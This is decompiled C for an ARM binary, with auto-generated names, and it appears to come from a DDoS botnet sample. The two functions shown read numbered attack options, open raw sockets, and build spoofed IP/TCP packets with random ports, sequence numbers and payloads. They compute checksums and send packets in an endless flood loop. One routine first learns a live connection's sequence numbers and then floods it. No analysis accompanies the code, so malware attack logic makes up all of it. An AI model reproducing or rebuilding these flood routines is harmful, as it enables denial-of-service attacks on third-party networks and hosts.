    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\0') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_160 = FUN_0005d280(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003ee88;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    local_160 = 0;
LAB_0003ee88:
    uVar35 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x02') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            uVar35 = FUN_0005d280(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    iVar22 = 0;
    local_190 = 0;
    local_1a4 = 0;
    pcVar25 = pcVar33;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar25 == '\x03') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_1a4 = FUN_0005d280(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003ef40;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      local_1a4 = 0;
    }
LAB_0003ef40:
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003ef90:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x04') {
          if (*(undefined2 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_190 = FUN_0005d280(**(undefined2 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003ef90;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      local_190 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\t') {
          if (*(undefined4 **)(pcVar33 + iVar23 * 0xc + 4) != (undefined4 *)0x0) {
            local_1a0 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar23 * 0xc + 4));
            goto LAB_0003eff8;
          }
          break;
        }
        iVar23 = iVar23 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (iVar22 != iVar23);
    }
    local_1a0 = 0;
LAB_0003eff8:
    cVar2 = '\x01';
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x05') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\x06') {
          local_17c = *(int *)(pcVar33 + iVar22 * 0xc + 4);
          local_188 = *(uint *)(pcVar33 + iVar22 * 0xc + 8);
          goto LAB_0003f098;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    local_17c = 0;
    local_188 = 0;
LAB_0003f098:
    bVar1 = true;
    bVar42 = true;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\f') {
          bVar42 = true;
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            bVar42 = cVar3 == '\0';
          }
          goto LAB_0003f110;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      bVar42 = true;
    }
LAB_0003f110:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar22 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\r') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            bVar1 = cVar3 == '\0';
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
    iVar22 = 0;
    uVar30 = 0;
    local_1b0 = 0;
    pcVar25 = pcVar33;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003f1c4:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      do {
        if (*pcVar25 == '\a') {
          if (*(undefined4 **)(pcVar33 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            uVar30 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar22 * 0xc + 4));
            goto LAB_0003f1c4;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      uVar30 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar25 = pcVar33;
      do {
        if (*pcVar25 == '\b') {
          local_1b0 = 0;
          if ((((*(undefined4 **)(pcVar33 + iVar23 * 0xc + 4) != (undefined4 *)0x0) &&
               (uVar32 = FUN_0005d278(**(undefined4 **)(pcVar33 + iVar23 * 0xc + 4)),
               uVar30 < uVar32)) && (uVar30 != 0)) &&
             (uVar32 = uVar32 + 1, local_1b0 = uVar30, uVar30 < uVar32)) {
            uVar9 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
            uVar29 = DAT_0008687c ^ DAT_0008686c;
            uVar26 = DAT_00086870 ^ DAT_00086880;
            uVar10 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar29 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            bVar40 = CARRY4(DAT_00086880,DAT_00086868);
            iVar23 = DAT_00086880 + DAT_00086868;
            iVar22 = DAT_00086884 + DAT_0008686c;
            DAT_00086868 = uVar26 ^ DAT_00086868;
            DAT_0008686c = uVar10 ^ DAT_0008686c;
            DAT_00086870 = uVar9 ^ DAT_00086870;
            DAT_00086874 = uVar29 ^ DAT_00086874;
            DAT_00086880 = uVar10 << 0xd | uVar26 >> 0x13;
            DAT_00086884 = uVar26 << 0xd | uVar10 >> 0x13;
            FUN_00037430(iVar23,iVar22 + (uint)bVar40,(uVar32 - uVar30) + 1,
                         (uint)(0xfffffffe < uVar32 - uVar30) - (uint)(uVar32 < uVar30));
            local_1b0 = uVar30 + extraout_r2;
          }
          goto LAB_0003f31c;
        }
        iVar23 = iVar23 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (iVar22 != iVar23);
      local_1b0 = 0;
    }
LAB_0003f31c:
    iVar22 = 0;
    bVar40 = cVar2 == '\0';
    if (cVar2 == '\0') {
      uVar30 = local_188;
      if (local_17c == 0) {
        uVar30 = uVar35;
      }
      iVar22 = FUN_00039f44(uVar30 & 0xffff,local_1a4,local_190,local_17c,local_2c);
    }
  }
  iVar23 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),0x2010);
  iVar6 = FUN_0005d44c(2,3,6);
  if (iVar6 != -1) {
    local_30 = 1;
    iVar7 = FUN_0005d34c(iVar6,0,3,&local_30,4);
    if (iVar7 != -1) {
      iVar7 = *(int *)(param_1 + 0xc);
      if (0 < iVar7) {
        iVar38 = 0;
        do {
          while (iVar7 = FUN_0005d44c(2,1,0), iVar7 != -1) {
            uVar30 = FUN_0005a8bc(iVar7,3,0);
            FUN_0005a8bc(iVar7,4,uVar30 | 0x800);
            puVar31 = (uint *)(*(int *)(param_1 + 0x14) + iVar38 * 0x18);
            if ((char)puVar31[1] == ' ') {
              local_3c = *puVar31;
            }
            else {
              bVar37 = 0x20 - (char)puVar31[1];
              uVar30 = FUN_0005d1a0(-1 << (uint)bVar37);
              uVar9 = DAT_00086870 ^ DAT_00086880;
              uVar10 = DAT_00086874 ^ DAT_00086884;
              uVar39 = DAT_0008687c ^ DAT_0008686c;
              uVar29 = DAT_00086878 ^ DAT_00086868;
              DAT_00086878 = uVar29 ^ DAT_00086870 << 0x11;
              DAT_00086884 = uVar9 << 0xd | uVar10 >> 0x13;
              uVar26 = puVar31[3];
              DAT_0008687c = uVar39 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              uVar32 = DAT_00086880 + DAT_00086868;
              DAT_00086868 = uVar9 ^ DAT_00086868;
              DAT_0008686c = uVar10 ^ DAT_0008686c;
              DAT_00086870 = uVar29 ^ DAT_00086870;
              DAT_00086874 = uVar39 ^ DAT_00086874;
              DAT_00086880 = uVar10 << 0xd | uVar9 >> 0x13;
              local_3c = FUN_0005d1a0(uVar32 & ~(-1 << (uint)bVar37));
              local_3c = local_3c | uVar26 & uVar30;
              puVar31[3] = local_3c;
              *puVar31 = local_3c;
            }
            local_40 = 2;
            local_3e = FUN_0005d1a8(local_160);
            FUN_0005d0ec(iVar7,&local_40);
            uVar44 = FUN_00062d38();
            do {
              local_54 = 0x10;
              iVar8 = FUN_0005d2b8(iVar6,&local_158,0x100,0x4000,auStack_50,&local_54);
              uVar32 = local_4c;
              uVar30 = local_13c;
              uVar5 = local_142;
              sVar4 = local_144;
              if (iVar8 == -1) break;
              if (((0x28 < iVar8) && (local_4c == local_3c)) && (local_144 == local_3e)) {
                if ((local_138 & 0x1200) == 0x1200) {
                  puVar31 = (uint *)(iVar23 + iVar38 * 0x2010);
                  *puVar31 = local_4c;
                  *(short *)((int)puVar31 + 6) = local_144;
                  *(undefined2 *)(puVar31 + 1) = local_142;
                  puVar31[2] = local_13c;
                  iVar7 = FUN_0005d278(local_140);
                  uVar9 = FUN_0005d1a0(iVar7 + 1);
                  puVar31[3] = uVar9;
                  FUN_00061140((int)puVar31 + iVar38 + 0x10,0,0x5e6);
                  *(undefined2 *)(puVar31 + 4) = 0x45;
                  *(undefined4 *)((int)puVar31 + 0x16) = 0x6400000;
                  uVar10 = FUN_00051bac();
                  puVar31[7] = uVar10;
                  uVar10 = puVar31[0xc];
                  puVar31[10] = uVar30;
                  puVar31[0xb] = uVar9;
                  *(short *)((int)puVar31 + 0x26) = sVar4;
                  *(undefined2 *)(puVar31 + 9) = uVar5;
                  puVar31[8] = uVar32;
                  if (bVar42) {
                    uVar26 = DAT_0008687c ^ DAT_0008686c;
                    uVar32 = DAT_00086878 ^ DAT_00086868;
                    DAT_00086878 = uVar32 ^ DAT_00086870 << 0x11;
                    uVar9 = DAT_00086870 ^ DAT_00086880;
                    sVar4 = (short)DAT_00086880 + (short)DAT_00086868;
                    uVar30 = DAT_00086874 ^ DAT_00086884;
                    DAT_0008686c = uVar30 ^ DAT_0008686c;
                    DAT_00086880 = uVar30 << 0xd | uVar9 >> 0x13;
                    DAT_00086884 = uVar9 << 0xd | uVar30 >> 0x13;
                    DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                    DAT_00086868 = uVar9 ^ DAT_00086868;
                    DAT_00086870 = uVar32 ^ DAT_00086870;
                    DAT_00086874 = uVar26 ^ DAT_00086874;
                  }
                  else {
                    uVar30 = FUN_0005d280(local_136);
                    sVar4 = FUN_0005d1a8(uVar30 >> 7);
                  }
                  *(ushort *)(puVar31 + 0xc) = (ushort)uVar10 & 0xe70f | 0x1850;
                  *(short *)((int)puVar31 + 0x32) = sVar4;
                  goto LAB_0003f488;
                }
                if ((local_138 & 0x500) != 0) break;
              }
              uVar45 = FUN_00062d38();
              iVar8 = (int)((ulonglong)uVar45 >> 0x20) -
                      ((int)((ulonglong)uVar44 >> 0x20) + (uint)((uint)uVar45 < (uint)uVar44));
              bVar41 = 5 < (uint)uVar45 - (uint)uVar44;
            } while (0 < (int)(iVar8 + (uint)bVar41) == SBORROW4(-iVar8,(uint)bVar41));
            FUN_00062d9c(iVar7);
          }
LAB_0003f488:
          iVar7 = *(int *)(param_1 + 0xc);
          iVar38 = iVar38 + 1;
        } while (iVar38 < iVar7);
      }
      if (local_17c == 0) {
        local_188 = uVar35;
      }
      local_188 = local_188 & 0xffff;
      uVar35 = local_1a4;
      if (local_190 == 0) {
        uVar35 = local_188;
      }
      if (local_1a4 == 0) {
        uVar35 = local_188;
      }
      local_194 = 0;
      do {
        if (0 < iVar7) {
          iVar7 = 0;
          puVar24 = (undefined8 *)(iVar23 + 0x24);
          do {
            if (iVar23 != 0) {
              iVar38 = *(int *)(param_1 + 0x14);
              if (!bVar40) {
                if (local_17c == 0) {
                  uVar30 = uVar35;
                  if (local_1a4 != 0 && local_1a4 < local_190) {
                    uVar32 = DAT_00086878 ^ DAT_00086868;
                    DAT_00086878 = uVar32 ^ DAT_00086870 << 0x11;
                    uVar10 = DAT_00086870 ^ DAT_00086880;
                    uVar9 = DAT_0008687c ^ DAT_0008686c;
                    uVar30 = DAT_00086874 ^ DAT_00086884;
                    DAT_0008687c = uVar9 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                    bVar42 = CARRY4(DAT_00086880,DAT_00086868);
                    iVar8 = DAT_00086880 + DAT_00086868;
                    iVar22 = DAT_00086884 + DAT_0008686c;
                    DAT_00086868 = uVar10 ^ DAT_00086868;
                    DAT_0008686c = uVar30 ^ DAT_0008686c;
                    DAT_00086870 = uVar32 ^ DAT_00086870;
                    DAT_00086874 = uVar9 ^ DAT_00086874;
                    DAT_00086880 = uVar30 << 0xd | uVar10 >> 0x13;
                    DAT_00086884 = uVar10 << 0xd | uVar30 >> 0x13;
                    FUN_00037430(iVar8,iVar22 + (uint)bVar42,(local_190 - local_1a4) + 1,
                                 (uint)(0xfffffffe < local_190 - local_1a4) -
                                 (uint)(local_190 < local_1a4));
                    uVar30 = extraout_r2_00 + local_1a4;
                  }
                  local_2c[0] = uVar30;
                  iVar22 = thunk_FUN_0005b8cc(uVar30);
                  if (iVar22 == 0) goto LAB_0003f990;
                  uVar32 = 0;
                  if (uVar30 < 8) {
                    uVar10 = DAT_00086868;
                    if (uVar30 != 0) {
LAB_0003fa34:
                      uVar9 = DAT_00086878 ^ uVar10;
                      uVar29 = DAT_00086870 ^ DAT_00086880;
                      uVar26 = DAT_0008687c ^ DAT_0008686c;
                      DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
                      uVar39 = DAT_00086874 ^ DAT_00086884;
                      DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                      DAT_00086868 = uVar29 ^ uVar10;
                      local_158 = DAT_00086880 + uVar10;
                      local_154 = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar10);
                      DAT_0008686c = uVar39 ^ DAT_0008686c;
                      DAT_00086870 = uVar9 ^ DAT_00086870;
                      DAT_00086874 = uVar26 ^ DAT_00086874;
                      DAT_00086880 = uVar39 << 0xd | uVar29 >> 0x13;
                      DAT_00086884 = uVar29 << 0xd | uVar39 >> 0x13;
                      FUN_00036ed0(iVar22 + uVar32,&local_158,uVar30 - uVar32);
                    }
                  }
                  else {
                    do {
                      uVar9 = DAT_0008687c ^ DAT_0008686c;
                      uVar26 = DAT_00086874 ^ DAT_00086884;
                      *(int *)(iVar22 + uVar32) = DAT_00086880 + DAT_00086868;
                      iVar8 = DAT_00086884 + DAT_0008686c;
                      DAT_0008686c = uVar26 ^ DAT_0008686c;
                      ((int *)(iVar22 + uVar32))[1] =
                           iVar8 + (uint)CARRY4(DAT_00086880,DAT_00086868);
                      uVar10 = DAT_00086874 << 0x11;
                      DAT_00086874 = uVar9 ^ DAT_00086874;
                      DAT_0008687c = uVar9 ^ (uVar10 | DAT_00086870 >> 0xf);
                      uVar10 = DAT_00086870 ^ DAT_00086880;
                      DAT_00086884 = uVar10 << 0xd | uVar26 >> 0x13;
                      DAT_00086880 = uVar26 << 0xd | uVar10 >> 0x13;
                      uVar10 = uVar10 ^ DAT_00086868;
                      uVar9 = DAT_00086878 ^ DAT_00086868;
                      DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
                      DAT_00086870 = uVar9 ^ DAT_00086870;
                      uVar9 = uVar32 + 0x10;
                      uVar32 = uVar32 + 8;
                      DAT_00086868 = uVar10;
                    } while (uVar9 <= uVar30);
                    if (uVar32 < uVar30) goto LAB_0003fa34;
                  }
                }
                else {
                  local_2c[0] = local_188;
                  iVar22 = thunk_FUN_0005b8cc(local_188);
                  if (iVar22 == 0) {
LAB_0003f990:
                    iVar22 = 0;
                  }
                  else {
                    FUN_00036ed0(iVar22,local_17c,local_188);
                  }
                }
              }
              iVar8 = iVar23 + iVar7 * 0x2010;
              FUN_00036ed0(iVar8 + 0x38,iVar22,local_2c[0]);
              if (bVar1) {
                uVar30 = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                uVar32 = DAT_00086880 + DAT_00086868 >> 2 | uVar30 * 0x40000000;
                uVar30 = uVar30 >> 2;
                uVar30 = uVar32 + uVar30 + (uint)CARRY4(uVar32,uVar30);
                uVar32 = DAT_0008687c ^ DAT_0008686c;
                uVar10 = DAT_00086874 ^ DAT_00086884;
                *(undefined *)(iVar8 + 0x18) =
                     (&DAT_000154b4)
                     [DAT_00086880 + DAT_00086868 & 3 |
                      (uVar30 - (((uint)((ulonglong)uVar30 * 0xaaaaaaab >> 0x20) & 0xfffffffe) +
                                uVar30 / 3)) * 4];
                uVar30 = DAT_00086874 << 0x11;
                DAT_00086874 = uVar32 ^ DAT_00086874;
                DAT_0008686c = uVar10 ^ DAT_0008686c;
                DAT_0008687c = uVar32 ^ (uVar30 | DAT_00086870 >> 0xf);
                uVar32 = DAT_00086870 ^ DAT_00086880;
                uVar30 = DAT_00086878 ^ DAT_00086868;
                DAT_00086884 = uVar32 << 0xd | uVar10 >> 0x13;
                DAT_00086878 = uVar30 ^ DAT_00086870 << 0x11;
                DAT_00086880 = uVar10 << 0xd | uVar32 >> 0x13;
                DAT_00086870 = uVar30 ^ DAT_00086870;
                DAT_00086868 = uVar32 ^ DAT_00086868;
              }
              *(short *)(iVar8 + 0x14) = (short)DAT_00086880 + (short)DAT_00086868;
              uVar32 = DAT_00086878 ^ DAT_00086868;
              DAT_00086878 = uVar32 ^ DAT_00086870 << 0x11;
              uVar9 = DAT_00086870 ^ DAT_00086880;
              uVar10 = DAT_0008687c ^ DAT_0008686c;
              DAT_00086868 = uVar9 ^ DAT_00086868;
              DAT_0008687c = uVar10 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              uVar30 = DAT_00086874 ^ DAT_00086884;
              DAT_00086874 = uVar10 ^ DAT_00086874;
              DAT_00086884 = uVar9 << 0xd | uVar30 >> 0x13;
              DAT_00086880 = uVar30 << 0xd | uVar9 >> 0x13;
              DAT_0008686c = uVar30 ^ DAT_0008686c;
              DAT_00086870 = uVar32 ^ DAT_00086870;
              uVar5 = FUN_0005d1a8((local_2c[0] & 0xffff) + 0x28 & 0xffff);
              *(undefined2 *)(iVar8 + 0x12) = uVar5;
              puVar36 = (undefined4 *)(iVar8 + 8);
              *(undefined2 *)(iVar8 + 0x1a) = 0;
              *(undefined4 *)(iVar8 + 0x28) = *puVar36;
              iVar11 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x10));
              iVar12 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x12));
              iVar13 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x14));
              iVar14 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x16));
              iVar15 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x18));
              iVar16 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x1a));
              iVar17 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x1c));
              iVar18 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x1e));
              iVar19 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x20));
              iVar20 = FUN_0005d280(*(undefined2 *)(iVar8 + 0x22));
              uVar30 = local_2c[0];
              uVar32 = iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 +
                       iVar19 + iVar20;
              if (0xffff < uVar32) {
                do {
                  uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
                } while (uVar32 >> 0x10 != 0);
              }
              puVar27 = (ushort *)(iVar8 + 0x24);
              iVar12 = 0;
              uVar10 = local_2c[0] + 0x14;
              *(ushort *)(iVar8 + 0x1a) = ~(ushort)uVar32;
              *(undefined2 *)(iVar8 + 0x34) = 0;
              iVar11 = FUN_0005d1a8(uVar10 & 0xffff);
              uVar26 = *(uint *)(iVar8 + 0x1c);
              uVar9 = *(uint *)(iVar8 + 0x20);
              uVar32 = uVar10;
              if (1 < (int)uVar10) {
                uVar32 = uVar30 + 0x12;
                iVar12 = 0;
                puVar28 = puVar27;
                if (5 < uVar32) {
                  uVar39 = (uVar32 >> 1) + 1;
                  uVar29 = uVar39 & 0xfffffffc;
                  auVar43 = ZEXT816(0);
                  uVar10 = uVar10 + uVar29 * -2;
                  uVar32 = uVar29;
                  puVar34 = puVar24;
                  do {
                    uVar44 = *puVar34;
                    puVar34 = puVar34 + 1;
                    uVar32 = uVar32 - 4;
                    auVar43 = VectorAdd(auVar43,uVar44,2,1);
                  } while (uVar32 != 0);
                  uVar44 = VectorAdd(auVar43._0_8_,auVar43._8_8_,4);
                  puVar27 = puVar27 + uVar29;
                  iVar12 = (int)uVar44 + (int)((ulonglong)uVar44 >> 0x20);
                  puVar28 = puVar27;
                  uVar32 = uVar10;
                  if (uVar39 == uVar29) goto LAB_0003fdbc;
                }
                do {
                  puVar27 = puVar28 + 1;
                  iVar12 = iVar12 + (uint)*puVar28;
                  uVar32 = uVar10 - 2;
                  bVar42 = 3 < uVar10;
                  uVar10 = uVar32;
                  puVar28 = puVar27;
                } while (bVar42);
              }
LAB_0003fdbc:
              if (uVar32 == 1) {
                iVar12 = iVar12 + (uint)(byte)*puVar27;
              }
              iVar13 = FUN_0005d1a8(*(undefined1 *)(iVar8 + 0x19));
              uVar32 = iVar11 + (uVar26 >> 0x10) + (uVar26 & 0xffff) + (uVar9 >> 0x10) +
                       (uVar9 & 0xffff) + iVar12 + iVar13;
              if (0xffff < uVar32) {
                do {
                  uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
                } while (uVar32 >> 0x10 != 0);
              }
              *(ushort *)(iVar8 + 0x34) = ~(ushort)uVar32;
              FUN_0005d31c(iVar6,(undefined2 *)(iVar8 + 0x10),uVar30 + 0x28,0x4000,
                           iVar38 + iVar7 * 0x18 + 8,0x10);
              iVar38 = FUN_0005d278(*puVar36);
              uVar21 = FUN_0005d1a0(local_2c[0] + iVar38);
              *puVar36 = uVar21;
              if (!bVar40) {
                thunk_FUN_0005ae1c(iVar22);
              }
            }
            puVar24 = puVar24 + 0x402;
            iVar7 = iVar7 + 1;
          } while (iVar7 < *(int *)(param_1 + 0xc));
        }
        if ((local_1b0 != 0) && (local_194 = local_194 + 1, (int)local_1b0 <= local_194)) {
          FUN_00063064(1);
          local_194 = 0;
        }
        if (local_1a0 != 0) {
          FUN_000630b0();
        }
        iVar7 = *(int *)(param_1 + 0xc);
      } while( true );
    }
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003febc @ 0003febc
// ---------------------------------------------------------

void FUN_0003febc(int param_1)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  int iVar11;
  int iVar12;
  undefined2 *puVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  int iVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  int iVar29;
  undefined4 uVar30;
  char *pcVar31;
  uint uVar32;
  int extraout_r2;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  byte bVar37;
  char *pcVar38;
  int iVar39;
  uint uVar40;
  uint uVar41;
  uint *puVar42;
  uint uVar43;
  uint uVar44;
  uint uVar45;
  uint uVar46;
  uint uVar47;
  int iVar48;
  uint uVar49;
  uint uVar50;
  uint uVar51;
  uint uVar52;
  uint uVar53;
  uint local_78;
  uint local_74;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar38 = *(char **)(param_1 + 0x18);
  if (pcVar38 == (char *)0x0) {
    iVar28 = 0;
    local_74 = 0;
    local_78 = 0;
    goto LAB_00040020;
  }
  local_74 = 0;
  local_78 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003ff40:
    local_74 = 0;
    iVar28 = *(int *)(param_1 + 0x10);
    if (iVar28 < 1) goto LAB_0003ffac;
LAB_0003ff68:
    iVar29 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\x01') {
        if (*(undefined2 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined2 *)0x0) {
          local_74 = FUN_0005d280(**(undefined2 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_0003ffac;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (iVar28 != iVar29);
    iVar28 = *(int *)(param_1 + 0x10);
    local_74 = 0;
  }
  else {
    iVar28 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\0') {
        if (*(undefined2 **)(pcVar38 + iVar28 * 0xc + 4) != (undefined2 *)0x0) {
          local_78 = FUN_0005d280(**(undefined2 **)(pcVar38 + iVar28 * 0xc + 4));
          goto LAB_0003ff40;
        }
        break;
      }
      iVar28 = iVar28 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar28);
    local_78 = 0;
    iVar28 = *(int *)(param_1 + 0x10);
    if (0 < iVar28) goto LAB_0003ff68;
LAB_0003ffac:
    iVar28 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar28) {
    iVar29 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\t') {
        if (*(undefined4 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined4 *)0x0) {
          iVar28 = FUN_0005d278(**(undefined4 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_00040020;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (iVar28 != iVar29);
  }
  iVar28 = 0;
LAB_00040020:
  iVar29 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar29 != 0) && (iVar11 = FUN_0005d44c(2,3,6), iVar11 != -1)) {
    local_28 = 1;
    iVar12 = FUN_0005d34c(iVar11,0,3,&local_28,4);
    if (iVar12 != -1) {
      iVar12 = *(int *)(param_1 + 0xc);
      if (0 < iVar12) {
        iVar48 = 0;
        iVar39 = 0;
        do {
          iVar12 = *(int *)(param_1 + 0x14);
          puVar13 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar29 + iVar39 * 4) = puVar13;
          FUN_00061140(puVar13 + 5,0,0x5dc);
          uVar32 = DAT_00086868;
          puVar13[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar43 = DAT_00086870 ^ DAT_00086880;
          DAT_00086868 = uVar43 ^ DAT_00086868;
          puVar13[4] = 0x640;
          uVar40 = DAT_00086874 ^ DAT_00086884;
          *puVar13 = 0x45;
          uVar32 = DAT_00086878 ^ uVar32;
          DAT_00086878 = uVar32 ^ DAT_00086870 << 0x11;
          uVar33 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086880 = uVar40 << 0xd | uVar43 >> 0x13;
          DAT_0008687c = uVar33 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086884 = uVar43 << 0xd | uVar40 >> 0x13;
          DAT_0008686c = uVar40 ^ DAT_0008686c;
          DAT_00086870 = uVar32 ^ DAT_00086870;
          DAT_00086874 = uVar33 ^ DAT_00086874;
          uVar10 = FUN_0005d1a8(0x3c);
          puVar13[1] = uVar10;
          uVar10 = FUN_0005d1a8(0x4000);
          uVar30 = *(undefined4 *)(iVar12 + iVar48);
          puVar13[3] = uVar10;
          *(undefined4 *)(puVar13 + 8) = uVar30;
          uVar30 = FUN_00051bac();
          uVar32 = DAT_00086878;
          local_2c = DAT_00086878;
          *(undefined4 *)(puVar13 + 6) = uVar30;
          if (local_74 == 0) {
            uVar43 = DAT_00086870 ^ DAT_00086880;
            local_30 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar33 = DAT_00086874 ^ DAT_00086884;
            uVar40 = uVar33 ^ DAT_0008686c;
